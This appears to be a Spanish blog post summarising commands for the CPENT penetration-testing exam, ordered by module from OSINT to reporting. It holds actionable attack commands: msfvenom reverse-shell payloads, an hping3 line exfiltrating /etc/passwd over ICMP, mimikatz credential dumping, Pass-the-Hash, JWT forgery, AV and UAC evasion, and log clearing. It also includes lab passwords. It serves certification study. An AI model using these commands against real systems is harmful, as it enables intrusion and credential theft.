# CPENT – Resumen de comandos para el examen

Dec 7, 2026 · @Cesar

Resumen práctico de comandos y herramientas por módulo, basado en tus laboratorios del curso CPENT, ordenado según el flujo de un pentest (reconocimiento → explotación → post-explotación → reporte). Úsalo como hoja de referencia durante la práctica del examen.

## Cómo usar esta guía y flujo del examen

El examen CPENT es 100% práctico (24h o 2×12h). No memorices comandos sueltos: domina el **flujo** y ten a mano la sintaxis. El orden que siguen tus laboratorios es el mismo que conviene en el examen:

1. **Reconocimiento / OSINT** — mapear la superficie de ataque (Módulo 1).
2. **Escaneo y enumeración** — hosts, puertos, servicios, versiones (nmap, db\_nmap).
3. **Explotación** — web, API, SMB, servicios, ingeniería social (Módulos 2–6).
4. **Escalada de privilegios** — Windows/Linux (Módulos 6, 8).
5. **Active Directory** — enumeración, Kerberoasting, PtH/PtT, tickets (Módulo 7).
6. **Movimiento lateral y pivoting** — rutas, túneles, chisel (Módulo 10).
7. **Especializados** — binary exploitation/fuzzing (Módulo 9), IoT (Módulo 11).
8. **Reporte** — documentar hallazgos y limpieza (Módulo 12).

**Credenciales recurrentes de los labs:** usuario `pentester` / contraseña `toor` (Parrot), y `Pa$$w0rd` en máquinas Windows del dominio `LPT.com` / `lpt.com`.

**Consejos de examen:** guarda toda salida (`-oA`, `-oN`, `-oX`), toma capturas de cada hallazgo y flag, y trabaja siempre desde Parrot Security como máquina de ataque (IP típica `192.168.0.18`).

## Metasploit Framework (transversal)

Metasploit aparece en casi todos los módulos: escaneo con base de datos, generación de payloads, handlers y post-explotación.

| Comando | Descripción |
| --- | --- |
| `sudo msfconsole` | Inicia la consola de Metasploit |
| `msfconsole -q -x "use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set lhost <IP>; set lport <PUERTO>; exploit"` | Arranca un handler en una sola línea |
| `db_status` / `workspace -a LPT` | Verifica BD PostgreSQL / crea workspace |
| `db_nmap -sP 192.168.0.0/24` | Ping sweep guardado en la BD |
| `db_nmap -sS -sV -A 192.168.0.2-70` | Escaneo SYN + versiones + agresivo en la BD |
| `db_nmap -v -sV 192.168.177.0/24` | Escaneo de versiones de toda la subred |
| `db_import nmapscan.xml` | Importa resultados de un XML de nmap |
| `hosts` / `services` / `hosts -c address,os_name` | Consulta tablas de la BD |
| `search ms17-010` / `search eternalblue` | Busca módulos/exploits |
| `use exploit/windows/smb/ms17_010_eternalblue` | Selecciona un exploit |
| `set RHOSTS` / `set LHOST` / `set PAYLOAD` / `show options` | Configura el módulo |
| `exploit` / `run` | Lanza el exploit |
| `sessions -l` / `sessions -i 1` | Lista / entra a una sesión |

**Generación de payloads con msfvenom:**

| Comando | Descripción |
| --- | --- |
| `msfvenom --list payloads` / `--list encoders` / `--help platforms` | Lista payloads, encoders y plataformas |
| `msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=8080 -e x86/shikata_ga_nai -f exe -o shell.exe` | EXE Windows cifrado con shikata\_ga\_nai |
| `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o payload.exe` | Payload meterpreter 64-bit |
| `msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b '\x00' lhost=<IP> lport=443 -f exe > shikata.exe` | 5 iteraciones, evita byte nulo |
| `msfvenom -p php/reverse_php lport=4444 lhost=<IP> > shell.php` | Webshell PHP |
| `python3 -m http.server 8000` | Servidor para entregar el payload a la víctima |

**Pattern / offset (para BOF):** `./pattern_create.rb -l 400 [-s ABC]` genera el patrón; dentro de gdb se usan `pattern_create` y `pattern_offset <valor_EIP/RIP>`.

**Anti-forense en Meterpreter:** `timestomp` (altera marcas MACE), `clearev`, `getsystem` (escala a SYSTEM).

## Módulo 1 — OSINT y mapeo de superficie de ataque

**OSINT de personas y dominios:**

| Comando | Descripción |
| --- | --- |
| `sherlock "Elon Musk"` | Busca un usuario en cientos de redes sociales |
| `maigret "Elon Musk" --html` | Perfila un usuario en 3000+ sitios y genera reporte HTML |
| `site:` `inurl:` `allintitle:` `filetype:` | Google Dorks (ver GHDB en exploit-db.com/google-hacking-database) |

También: `theHarvester`, Recon-ng, SpiderFoot, buckets.grayhatwarfare.com (cloud), cylect.io.

**Descubrimiento de hosts y escaneo:**

| Comando | Descripción |
| --- | --- |
| `netdiscover -i eth0 -p` | Descubrimiento pasivo por ARP |
| `sudo netdiscover -i eth0 -r 192.168.0.0/24` | Descubrimiento activo de un rango |
| `nmap -sn 192.168.0.0/24` | Ping sweep (hosts vivos) |
| `nmap -sT 192.168.0.0/24` | TCP connect scan |
| `nmap -O 192.168.0.X` | Fingerprinting de SO |
| `dmitry -pf <IP>` / `dmitry -pb <IP>` | Escaneo de puertos / banner grabbing |

**hping3 (escaneo y scripting TCL):**

| Comando | Descripción |
| --- | --- |
| `sudo hping3 --scan known <IP> -S` | Escanea puertos conocidos (/etc/services) con flag SYN |
| `sudo hping3 --scan '0-3000' <IP> -S` | Escanea un rango de puertos |
| `sudo hping3 -2 -p 500 <IP> -d 139 -E attack.sig` | Envía datos UDP a un puerto |
| `sudo hping3 <IP> --listen signature --safe --icmp` | Escucha/recibe archivos por ICMP |
| `sudo hping3 <IP> --icmp -d 100 --sign signature --file /etc/passwd` | Exfiltra un archivo por ICMP |

**Captura y guardado:** `sudo tcpdump -i eth1 -nX`, `sudo wireshark`; convertir XML de nmap a HTML con `xsltproc -o scanresults.html /usr/share/nmap/nmap.xsl scan.xml`.

**Bash scripting:** automatiza nmap + hydra (p. ej. `nmap -sP $ip_range -oG out.txt`, `nmap -p 21 $(cat open.txt) -oG final.txt`).

## Módulo 2 — Ingeniería social

| Comando | Descripción |
| --- | --- |
| `sudo su` (contraseña `toor`) | Eleva a root antes de las herramientas |
| `setoolkit` | Lanza el Social-Engineer Toolkit (SET) |
| `pluma dark-phish.py` | Edita el script (cambiar `127.0.0.1` por la IP atacante, línea 30) |
| `python3 dark-phish.py` | Lanza la campaña de phishing |

En SET, los vectores típicos del examen: **Website Attack Vectors** (clonado de sitios / credential harvester) y **PowerShell Attack Vectors** (opción 9). El payload PowerShell generado queda en `/root/.set/reports/powershell/`.

## Módulo 3 — Web Application Penetration Testing

**Footprinting y fingerprinting web:**

| Comando | Descripción |
| --- | --- |
| `whatweb www.luxurytreats.com` | Identifica tecnologías/CMS del sitio |
| `whatweb -v www.luxurytreats.com` | Salida detallada (verbose) |
| `whatweb --log-verbose=report www.luxurytreats.com` | Exporta el resultado a archivo |

**Enumeración WordPress y exploits:**

| Comando | Descripción |
| --- | --- |
| `wpscan --url http://www.cpent.com --enumerate p` | Enumera plugins de WordPress |
| `wpscan --url <URL> --enumerate u` | Enumera usuarios |
| `searchsploit ebook download 1.1` | Busca exploits públicos del plugin |
| `searchsploit -m 39575` | Copia el exploit (id 39575) al directorio actual |
| `dirbuster` | Fuerza bruta de directorios/archivos (hallar la webshell) |

**SQL Injection con sqlmap:**

| Comando | Descripción |
| --- | --- |
| `sqlmap -u "<URL>" --dbs` | Enumera bases de datos |
| `sqlmap -u "<URL>" --method POST --data "<POST>" -p '<param>' -D hotel --tables` | Lista tablas de la BD hotel |
| `sqlmap -u "<URL>" --method POST --data "<POST>" -p '<param>' -D hotel -T CustomerLogin --dump` | Vuelca una tabla |

**Webshell y shells inversas:**

| Comando | Descripción |
| --- | --- |
| `msfvenom -p php/reverse_php lport=4444 lhost=<IP> > shell.php` | Crea webshell PHP |
| `python3 -m http.server 8000` | Comparte el payload |
| `nc -lvp 4444` | Listener de Netcat |
| `net user` / `net user Administrator` (vía command injection) | Enumera cuentas desde la web |

**Log4j (Log4Shell):** `docker run --network host log4j-shell-poc`, listener `nc -lvp 9001`, y `python3 poc.py --userip <IP> --webport 8000 --lport 9001`.

También útiles: Nikto, Gobuster, WhatWeb, Burp Suite (intercept/repeater), IDOR (cambiar `id=1` a `id=2` en la URL).

## Módulo 4 — API y JSON Web Token (JWT)

| Comando | Descripción |
| --- | --- |
| `sudo nano /etc/hosts` | Añade la entrada del host objetivo |
| `nmap -sS <IP>` / `nmap -sV <IP>` | Descubre puertos y servicios de la API |
| `curl -o docker-compose.yml <URL>` | Descarga el despliegue de crAPI (OWASP) |
| `cd jwt_tool/` | Entra al directorio de jwt\_tool |
| `python3 jwt_tool.py <token>` | Decodifica cabecera y payload del JWT |
| `python3 jwt_tool.py <token> -C -d /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt` | Fuerza bruta de la clave secreta de firma |

**Ataques a JWT (manuales con jwt.io):**

- **Algoritmo `none`:** cambiar el header de `RS256` a `none` para forjar un token sin firma de un usuario inexistente.
- **Base64URL encode:** usar base64.guru para re-codificar header/payload modificados.
- **Escalada:** modificar el payload (p. ej. añadir `["user:admin"]`) y reemplazar el Bearer token en la cabecera `Authorization` vía Burp Repeater.

Flujo típico: interceptar con Burp → copiar token → analizar/forjar con jwt\_tool o jwt.io → reenviar la petición modificada.

## Módulo 5 — Evasión de defensas perimetrales

**Evasión de firewall / IDS con nmap:**

| Comando | Descripción |
| --- | --- |
| `nmap -sS -O certifiedhacker.com` | SYN stealth scan + SO |
| `nmap -f certifiedhacker.com` | Fragmenta paquetes para evadir |
| `nmap -mtu 24 certifiedhacker.com` | Fragmenta con MTU específico |
| `nmap --source-port 53 certifiedhacker.com` | Spoofea el puerto de origen (DNS) |
| `nmap -sT -Pn --spoof-mac Dell certifiedhacker.com` | Spoofea la MAC de un fabricante |
| `nmap -sC 192.168.0.51 -n` | Scripts por defecto sin resolución DNS |
| `nmap --script http-waf-detect certifiedhacker.com` | Detecta WAF |

También: `whatwaf -u <URL>` para identificar el WAF.

**iptables (simular/comprender el filtrado):**

| Comando | Descripción |
| --- | --- |
| `sudo iptables -P INPUT DROP` | Bloquea todo el tráfico entrante |
| `sudo iptables -L` | Lista las reglas |
| `sudo iptables -F` | Limpia las reglas |
| `sudo iptables -A INPUT -j REJECT --reject-with icmp-host-prohibited` | Emula respuesta de un ACL |
| `sudo iptables -P INPUT ACCEPT` | Restablece la política por defecto |

**Proxychains:**

| Comando | Descripción |
| --- | --- |
| `pluma /etc/proxychains.conf` | Configura la cadena de proxies |
| En msfconsole: `search socks` | Módulo de servidor SOCKS proxy |
| `sudo proxychains nmap -sS <IP>` | Escanea a través de proxychains |

**Evasión de Windows Defender:** generar código PowerShell con `setoolkit` (vector 9), entregarlo a la víctima y recibir una sesión meterpreter en Parrot.

## Módulo 6 — Windows Exploitation y escalada de privilegios

**Enumeración SMB y EternalBlue:**

| Comando | Descripción |
| --- | --- |
| `nmap --script smb-os-discovery <IP>` | Descubre SO vía SMB |
| `nmap -sC <IP>` | Scripts por defecto |
| `use auxiliary/scanner/smb/smb_ms17_010` | Verifica vulnerabilidad MS17-010 |
| `use exploit/windows/smb/ms17_010_eternalblue` | Exploit EternalBlue |

**Payload + handler (client-side):**

| Comando | Descripción |
| --- | --- |
| `msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b '\x00' lhost=<IP> lport=443 -f exe > shikata.exe` | Genera payload evadido |
| `use exploit/multi/handler` + `set payload windows/meterpreter/reverse_tcp` + `exploit` | Handler a la escucha |
| `searchsploit videocharge studio` | Busca exploit de app vulnerable |

**Post-explotación / escalada en meterpreter:**

| Comando | Descripción |
| --- | --- |
| `sysinfo` / `getuid` | Información del sistema y usuario |
| `getsystem` | Escala a NT AUTHORITY\\SYSTEM |
| `hashdump` | Vuelca hashes SAM |
| `run post/windows/manage/enable_rdp` | Habilita RDP en la víctima |
| `load powershell` + `powershell_shell` | Accede a PowerShell desde meterpreter |

**Crackeo de hashes:** `export CPUID_DISABLE=1` y `sudo john --format=nt hashes.txt` (John the Ripper); o hashcat.

**Cuentas y RDP (desde shell):** `net user test test /add`, `net localgroup "Remote Desktop Users" CPENT /add`, `net localgroup "Administrators" CPENT /add`.

**LOLBins / LOLBAS:** `certutil -decode` (decodifica base64), `bitsadmin`, `Invoke-WebRequest -Uri <URL> -OutFile <ruta>` para descargar.

**PowerShell Empire:** `powershell-empire server` + `powershell-empire client`; `agents` (lista agentes), `usemodule powershell_situational_awareness_host_winenum`, `usemodule powershell_privesc_bypassuac_fodhelper` (bypass UAC), `mimikatz`; GUI = Starkiller en `http://localhost:1337`.

## Módulo 7 — Active Directory Penetration Testing

**Enumeración básica del dominio:**

| Comando | Descripción |
| --- | --- |
| `net user` / `net user /domain` | Usuarios locales / del dominio |
| `net user <usuario> /domain` | Detalle de un usuario del dominio |
| `rpcclient -U <user> <IP>` | Enumeración RPC (usuarios, políticas, shares) |
| `sudo nmap -p 389 -T4 -A 192.168.177.0/24` | Enumera DC vía LDAP |

**Enumeración con PowerView / BloodHound / NetExec:**

| Comando | Descripción |
| --- | --- |
| `Import-Module .\PowerView.ps1` | Carga PowerView |
| `Get-NetUser` | Enumera usuarios (busca pre-auth en useraccountcontrol) |
| `set-executionpolicy Bypass` | Evita la política de ejecución en la sesión |
| SharpHound + BloodHound | Recolección y análisis de rutas de ataque |
| NetExec (nxc) | Brute-force SMB y acceso a shares del DC |

**Kerberoasting:**

- PowerShell: `Invoke-Kerberoast -OutputFormat HashCat | Select-Object -ExpandProperty hash | Out-File -Encoding ASCII kerb-Hash1.txt`
- Rubeus: `Rubeus.exe kerberoast /format:hashcat > Hashfile`
- Impacket: `impacket-GetUserSPNs -request LPT.com/CPENT`
- Crackeo: `hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt` (`-m 1000` = NTLM, `-a 0` = diccionario)

**Mimikatz — volcado de credenciales:**

| Comando | Descripción |
| --- | --- |
| `privilege::debug` | Habilita SeDebugPrivilege |
| `token::elevate` | Eleva privilegios del token |
| `sekurlsa::logonpasswords` | Vuelca credenciales de LSASS (NTLM/SHA1) |
| `sekurlsa::msv` | Vuelca hashes de usuarios locales/dominio |
| `sekurlsa::tickets` / `sekurlsa::tickets /export` | Lista / exporta tickets Kerberos |
| `lsadump::lsa` | Vuelca secretos de LSA |

**Pass-the-Hash / Pass-the-Ticket / Overpass-the-Hash:**

- PtH: `sekurlsa::pth /user:<usuario> /domain:LPT.com /ntlm:<hash> /run:"<comando>"`
- PtT: `kerberos::ptt <ruta.kirbi>`
- Overpass-the-Hash: `sekurlsa::pth /user:Administrator /domain:LPT.com /sha1:<SHA1> /aes256:<AES256>`
- PsExec: `use exploit/windows/smb/psexec` (Metasploit) o `psexec.exe \\<host> cmd.exe`

**Meterpreter en el dominio:** `background`, `sessions -i 1`, `load extapi` (ADSI), `load kiwi` + `kiwi_cmd kerberos::list`. Golden/Silver Ticket se crean con mimikatz (`kerberos::golden`). El PtH evita crackear el hash: se pasa directamente para autenticar.

## Módulo 8 — Linux Exploitation y escalada de privilegios

**Acceso y escaneo de vulnerabilidades:**

| Comando | Descripción |
| --- | --- |
| `ssh ubuntu@192.168.0.51` | Conexión SSH al objetivo |
| `nmap -sV --script=vuln 192.168.0.51` | Escaneo de vulnerabilidades (NSE) |
| `searchsploit vsftpd` / `searchsploit screen 4.5.0` | Busca exploits del servicio/binario |

**Enumeración para escalada:**

| Comando | Descripción |
| --- | --- |
| `sudo -l` | Comandos que el usuario puede correr como sudo |
| `chmod 755 linpeas.sh && ./linpeas.sh` | Enumera servicios/binarios vulnerables |
| `python3 ./suid3num.py` | Detecta binarios con bit SUID explotables |
| `find / -perm -4000 -type f 2>/dev/null` | Busca binarios SUID manualmente |

Flujo típico del lab: LinPEAS/SUID3NUM detectan SUID sospechosos → `searchsploit` encuentra el exploit (p. ej. GNU Screen 4.5.0) → se compila y ejecuta para obtener root. También repasa capabilities (`getcap -r / 2>/dev/null`), cron jobs y variables PATH.

## Módulo 9 — Reverse Engineering, Fuzzing y Binary Exploitation

**Análisis estático del binario:**

| Comando | Descripción |
| --- | --- |
| `strings <bin>` | Extrae cadenas legibles |
| `xxd <bin>` | Volcado hexadecimal |
| `rabin2 -z <bin>` | Cadenas de la sección .data |
| `file <bin>` / `file -i <bin>` | Tipo y MIME del binario |
| `readelf -h <bin>` | Cabecera ELF |
| `readelf -l <bin>` / `-S` / `-s` | Program headers / secciones / símbolos |
| `readelf -x .text <bin>` | Volcado hex de .text |
| `objdump -d <bin>` | Desensambla |
| `objdump -d -M intel <bin>` | Desensambla en sintaxis Intel |
| `objdump -M intel --start-address=0x4005f6 -d <bin>` | Desensambla desde una dirección |

**Análisis dinámico / debugging:**

| Comando | Descripción |
| --- | --- |
| `radare2 <bin>` (luego `?`, `aaa`, `pdf`) | Framework de RE |
| `gdb <bin>` → `disassemble main` | Debugger; desensambla main |
| `gdb -q <bin>` | Modo silencioso |
| `x/s $rip` | Examina el registro RIP como string |
| `ltrace <bin>` / `strace <bin>` | Traza llamadas a librerías / syscalls |
| `valgrind -q <bin>` | Detecta errores de memoria |

**Buffer overflow (offset del EIP/RIP):**

- En gdb (plugin): `pattern_create 400 in.txt`, luego `r < in.txt`, y `pattern_offset 0x41413741` para hallar el offset.
- Compilar vulnerable: `gcc -o stack_gdb -g -z execstack -fno-stack-protector stack.c`
- Ret2libc: `gcc -fno-stack-protector -z noexecstack -g -o retlib_gdb retlib.c`

**ROP / shellcode:**

- Buscar gadgets `ret`: `objdump -d /lib/x86_64-linux-gnu/libc.so.6 | grep -B5 ret`
- Shellcode a hex: `echo -n /bin/sh | xxd -p`
- Inyectar en variable de entorno: `export HACK=$(python -c 'print "\x31\xc0..."')`

**Protecciones y fuzzing:**

| Comando | Descripción |
| --- | --- |
| `checksec <bin>` | Canary, NX, PIE/ASLR, RELRO |
| `gcc -fsanitize=address -ggdb -o test test.c` | Compila con AddressSanitizer (ASAN) |
| AFL (American Fuzzy Lop) | Fuzzing guiado por cobertura |
| `nc localhost 9999` | Conecta a un servicio para fuzzear (p. ej. enviar `HELP`) |

Herramientas GUI: **Ghidra** (decompilador) y **edb** (debugger). Recuerda: PIE implementa ASLR; NX marca la pila como no ejecutable.

## Módulo 10 — Movimiento lateral y pivoting

**Pivoting con Metasploit:**

| Comando | Descripción |
| --- | --- |
| `service postgresql start` + `msfconsole` | Inicia BD y consola |
| `search ssh_login` | Módulo de login SSH |
| `sessions -l` | Lista sesiones activas |
| `ipconfig` (en meterpreter) | Revela interfaces/subredes internas |
| `background` | Envía la sesión al fondo |
| `route add 10.1.1.0/24 2` | Añade ruta a la 2ª subred vía la sesión 2 |
| `nmap 192.168.0.100` | Escanea la nueva red a través del pivote |

**HTTP tunneling con Chisel:**

| Comando | Descripción |
| --- | --- |
| `curl https://i.jpillora.com/chisel! \| bash` | Instala Chisel en ambas máquinas |
| `sudo chisel server -p 80 --reverse` | Servidor Chisel (reverse) en el atacante |
| `chisel client <IP_atacante>:80 R:2222:127.0.0.1:22` | Cliente: reenvía SSH de la víctima al puerto 2222 |
| `ssh -p 2222 bob@127.0.0.1` | SSH a la víctima a través del túnel HTTP |

Idea clave: encapsular tráfico no-HTTP (SSH) dentro de HTTP/HTTPS para evadir firewalls que solo permiten 80/443. Captura el tráfico del túnel con Wireshark (`eth0`).

## Módulo 11 — IoT Penetration Testing

**Análisis y emulación de firmware (FIRMADYNE):**

| Comando | Descripción |
| --- | --- |
| `binwalk <firmware>` | Analiza y extrae el sistema de archivos del firmware |
| `sudo python3 scripts/tar2db.py -i 1 -f images/1.tar.gz` | Carga el filesystem en la BD |
| `sudo bash scratch/1/run.sh` | Emula el firmware (crea TAP + ruta) |
| `sudo python3 analyses/webAccess.py 1 192.168.0.100 log.txt` | Prueba acceso web al firmware emulado |
| `sudo python3 analyses/runExploits.py -t 192.168.0.100 -o exploits/exploit -e x` | Ejecuta exploits contra el firmware |

**Protocolos IoT / médicos (DICOM) y descubrimiento:**

| Comando | Descripción |
| --- | --- |
| `nmap -sV -p 4242 --script dicom-ping <IP>` | Detecta servidor DICOM |
| `sudo python pholus3.py eth0 -rq -stimeout 10` | Descubrimiento mDNS |
| `sudo python pholus3.py eth0 -afre -stimeout 1000` | Ataque/consultas mDNS |
| `wireshark` (+ dissector Lua) | Analiza tráfico DICOM |

También repasa: análisis de radio (SDR), protocolos seriales (UART/`minicom`), y enumeración SNMP (`snmpwalk`, `onesixtyone`).

## Módulo 12 — Report Writing y acciones post-test

El reporte vale puntos en el examen: documenta cada hallazgo con evidencia (capturas), impacto, nivel de riesgo (CVSS) y remediación.

| Herramienta / acción | Descripción |
| --- | --- |
| **Dradis** | Framework de colaboración y generación de reportes |
| Importar salida en Dradis | Subir output con el plugin `Dradis::Plugins::Nmap` (y otros) |
| Estructura del reporte | Resumen ejecutivo, alcance, metodología, hallazgos, evidencias, remediación |

**Acciones post-testing (limpieza):**

- Eliminar payloads, webshells y archivos subidos a los objetivos.
- Borrar usuarios/cuentas creados durante las pruebas.
- Restaurar configuraciones alteradas (p. ej. reglas de firewall, `iptables`, RDP).
- Limpiar logs y artefactos según el alcance acordado.
- Confirmar que no quedan accesos persistentes (backdoors, tareas programadas, claves SSH).
